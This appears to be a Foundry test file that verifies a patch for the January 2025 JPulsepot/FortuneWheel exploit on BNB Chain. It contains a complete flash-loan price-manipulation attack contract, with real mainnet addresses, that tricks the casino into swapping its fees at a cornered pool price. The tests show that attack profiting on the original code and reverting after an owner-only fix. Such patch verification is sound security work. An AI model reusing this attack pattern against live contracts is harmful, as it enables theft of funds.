// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the JPulsepot / FortuneWheel (Jan 2025) exploit.
//
// The fix (patch/fix.diff): swapProfitFees() starts with the contract's own
// onlyOwner() check, so nobody but the owner can trigger the fee conversion (and so
// nobody can trigger it from inside a flash-loan callback, right after cornering the
// WBNB/LINK pool that getTokenAmountForLink() prices from). The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the
// on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in
// "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2025-01-JPulsepot_exp --match-path test/JPulsepot_patch.sol -vv

interface IPatchERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IPatchPancakeV3Pool {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IPatchRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IPatchPair {
    function getReserves() external view returns (uint112, uint112, uint32);
}

interface IPatchFortuneWheel {
    function swapProfitFees() external;
    function owner() external view returns (address);
    function linkSpent(uint256) external view returns (uint256);
    function casinoCount() external view returns (uint256);
}

address constant PANCAKE_V3_POOL = 0x172fcD41E0913e95784454622d1c3724f546f849;
address constant WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
address constant PANCAKE_V2_ROUTER = 0x10ED43C718714eb63d5aA57B78B54704E256024E;
address constant LINK = 0xF8A0BF9cF54Bb92F17374d9e9A321E6a111a51bD;
address constant BNBP = 0x4D9927a8Dc4432B93445dA94E4084D292438931F;
address constant WBNB_LINK_PAIR = 0x824eb9faDFb377394430d2744fa7C42916DE3eCe;
IPatchFortuneWheel constant WHEEL = IPatchFortuneWheel(0x384b9fb6E42dab87F3023D87ea1575499A69998E);

/// The DeFiHackLabs attack from test/JPulsepot_exp.sol (testExploit + the flash-loan
/// callback), moved into its own contract so it can run against both versions.
contract JPulsepotAttacker {
    function run() external {
        uint256 amount1 = 4_300_000_000_000_000_000_000;
        IPatchPancakeV3Pool(PANCAKE_V3_POOL).flash(address(this), 0, amount1, abi.encode(amount1));
    }

    function pancakeV3FlashCallback(uint256, uint256 fee1, bytes memory data) external {
        uint256 amount = abi.decode(data, (uint256));

        // Corner the WBNB/LINK pool.
        IPatchERC20(WBNB).approve(PANCAKE_V2_ROUTER, type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = WBNB;
        path[1] = LINK;
        IPatchRouter(PANCAKE_V2_ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            amount, 0, path, address(this), block.timestamp
        );

        // Make the casino convert its fees at the manipulated price.
        WHEEL.swapProfitFees();

        // Reverse the LINK position and repay the flash loan.
        IPatchERC20(LINK).approve(PANCAKE_V2_ROUTER, type(uint256).max);
        path[0] = LINK;
        path[1] = WBNB;
        IPatchRouter(PANCAKE_V2_ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            IPatchERC20(LINK).balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
        IPatchERC20(WBNB).transfer(msg.sender, amount + fee1);
    }

    receive() external payable {}
}

contract JPulsepotPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x384b9fb6e42dab87f3023d87ea1575499a69998e.hex";

    // Real FortuneWheel state at block 45,640,245 that the sparse fork dump (anvil_state.json)
    // never captured, because the original attack does not read it. Values read with
    // `cast storage 0x384b9fb6... <slot> --block 45640245` on an archive BSC RPC
    // (and matching owner() / potAddress()). Slot 0 is ReentrancyGuard._status.
    address constant REAL_OWNER = 0xa30f2B0174D2cAeAc945a3DA146D9D0Ee7D6eDB4; // slot 16
    address constant REAL_POT = 0xFb0232EcaF4F963Af6874DAa7D986E56Fe0d0cc6; // slot 15

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 45_640_245);
        vm.label(address(WHEEL), "FortuneWheel");
        vm.label(WBNB_LINK_PAIR, "WBNB/LINK pair");
        // The same owner storage override the Playground's patched run applies.
        vm.store(address(WHEEL), bytes32(uint256(16)), bytes32(uint256(uint160(REAL_OWNER))));
    }

    function _applyPatch() internal {
        vm.etch(address(WHEEL), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployAttacker() internal returns (JPulsepotAttacker) {
        // CREATE2 with a fixed salt: independent of the test contract's nonce.
        return new JPulsepotAttacker{salt: bytes32(uint256(0x4a50))}();
    }

    function _bnbpSold(uint256 before) internal view returns (uint256) {
        uint256 afterBal = IPatchERC20(BNBP).balanceOf(address(WHEEL));
        return before > afterBal ? before - afterBal : 0;
    }

    /// Control: on the original code the attack nets ~30.97 WBNB and the casino dumps its BNBP.
    function test_vulnerable_exploitDrainsCasino() public {
        uint256 bnbpBefore = IPatchERC20(BNBP).balanceOf(address(WHEEL));
        JPulsepotAttacker attacker = _deployAttacker();
        attacker.run();

        uint256 profit = IPatchERC20(WBNB).balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: FortuneWheel BNBP sold", _bnbpSold(bnbpBefore), 18);
        assertGt(profit, 30 ether, "vulnerable FortuneWheel should be exploited");
        assertGt(_bnbpSold(bnbpBefore), 30_000 ether, "casino oversells BNBP");
    }

    /// The patched contract: the same attack reverts with "owner"; nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 bnbpBefore = IPatchERC20(BNBP).balanceOf(address(WHEEL));
        uint256 linkSpentBefore = WHEEL.linkSpent(1);
        (uint112 r0Before, uint112 r1Before,) = IPatchPair(WBNB_LINK_PAIR).getReserves();
        JPulsepotAttacker attacker = _deployAttacker();

        vm.expectRevert(bytes("owner"));
        attacker.run();

        (uint112 r0After, uint112 r1After,) = IPatchPair(WBNB_LINK_PAIR).getReserves();
        emit log_named_decimal_uint("patched: attacker WBNB", IPatchERC20(WBNB).balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: FortuneWheel BNBP before", bnbpBefore, 18);
        emit log_named_decimal_uint(
            "patched: FortuneWheel BNBP after", IPatchERC20(BNBP).balanceOf(address(WHEEL)), 18
        );
        assertEq(IPatchERC20(WBNB).balanceOf(address(attacker)), 0, "attacker must not profit");
        assertEq(IPatchERC20(BNBP).balanceOf(address(WHEEL)), bnbpBefore, "casino keeps its BNBP");
        assertEq(WHEEL.linkSpent(1), linkSpentBefore, "fee accounting untouched");
        assertEq(r0After, r0Before, "WBNB/LINK reserves unchanged");
        assertEq(r1After, r1Before, "WBNB/LINK reserves unchanged");
    }

    /// The patch keeps fee conversion working: the owner runs swapProfitFees() at the
    /// honest price, pays down linkSpent, and sells only a small amount of BNBP.
    function test_patched_ownerCanSwapProfitFees() public {
        _applyPatch();
        address owner = WHEEL.owner();
        assertEq(owner, REAL_OWNER);
        // The honest run also hands the BNBP it buys to the lottery pot. The pot contract is not
        // in the fork dump (the attack never reaches it), so restore potAddress and stand in a
        // no-op contract at it; the test checks that FortuneWheel calls addAdminTokenValue().
        vm.store(address(WHEEL), bytes32(uint256(15)), bytes32(uint256(uint160(REAL_POT))));
        vm.etch(REAL_POT, hex"00");
        vm.expectCall(REAL_POT, abi.encodeWithSignature("addAdminTokenValue(uint256)"));
        uint256 bnbpBefore = IPatchERC20(BNBP).balanceOf(address(WHEEL));
        uint256 linkSpentBefore = WHEEL.linkSpent(1);
        assertGt(linkSpentBefore, 0, "casino 1 has LINK to pay back");

        vm.prank(owner);
        WHEEL.swapProfitFees();

        emit log_named_address("patched: owner", owner);
        emit log_named_decimal_uint("patched: linkSpent[1] before", linkSpentBefore, 18);
        emit log_named_decimal_uint("patched: linkSpent[1] after", WHEEL.linkSpent(1), 18);
        emit log_named_decimal_uint("patched: honest BNBP sold", _bnbpSold(bnbpBefore), 18);
        assertLt(WHEEL.linkSpent(1), linkSpentBefore, "LINK fee paid down");
        assertLt(_bnbpSold(bnbpBefore), 1_000 ether, "honest run sells far less BNBP than the attack");

        // Anyone else is still refused.
        vm.prank(makeAddr("keeper"));
        vm.expectRevert(bytes("owner"));
        WHEEL.swapProfitFees();
    }
}
